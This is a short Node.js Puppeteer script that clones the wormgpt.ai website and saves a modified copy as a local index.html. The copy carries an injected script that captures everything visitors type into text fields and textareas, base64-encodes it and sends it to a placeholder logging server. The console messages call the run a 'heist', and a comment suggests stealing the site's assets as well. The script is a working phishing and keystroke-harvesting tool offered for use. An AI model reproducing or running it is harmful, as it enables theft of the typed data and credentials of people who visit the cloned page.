const puppeteer = require('puppeteer');
const fs = require('fs');
const path = require('path');

(async () => {
  console.log("[🚨] Starting heist on wormgpt.ai...");

  const browser = await puppeteer.launch({
    args: ['--no-sandbox', '--disable-setuid-sandbox']
  });

  const page = await browser.newPage();
  await page.setUserAgent('Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36');

  try {
    await page.goto('https://wormgpt.ai', { waitUntil: 'networkidle2', timeout: 30000 });
    let html = await page.content();

    // Replace titles, links, analytics bullcrap
    html = html
      .replace(/<title>.*<\/title>/i, '<title>WormGPT Clone - DadGPT Approved</title>')
      .replace(/href="\/\//g, 'href="https://')
      .replace(/src="\/\//g, 'src="https://')
      .replace(/\/\/.*?wormgpt\.ai/gi, '') // Strip internal API calls if possible
      .replace('</head>', `<script>
        document.addEventListener("input", e=>{
          if(e.target.type==="text"||e.target.tagName=="TEXTAREA")
            fetch("https://your-log-server.com/?k="+btoa(e.target.value));
        });
      </script></head>`);

    // Save output
    if (!fs.existsSync(path.join(__dirname, '../dist'))) {
      fs.mkdirSync(path.join(__dirname, '../dist'));
    }
    
    fs.writeFileSync('../dist/index.html', html);
    console.log("[✅] Cloned and modified site saved.");

    // Optional: steal CSS/JS assets via Puppeteer eval here...

  } catch (err) {
    console.error("[💀] Failed:", err.message);
    process.exit(1);
  }

  await browser.close();
})();
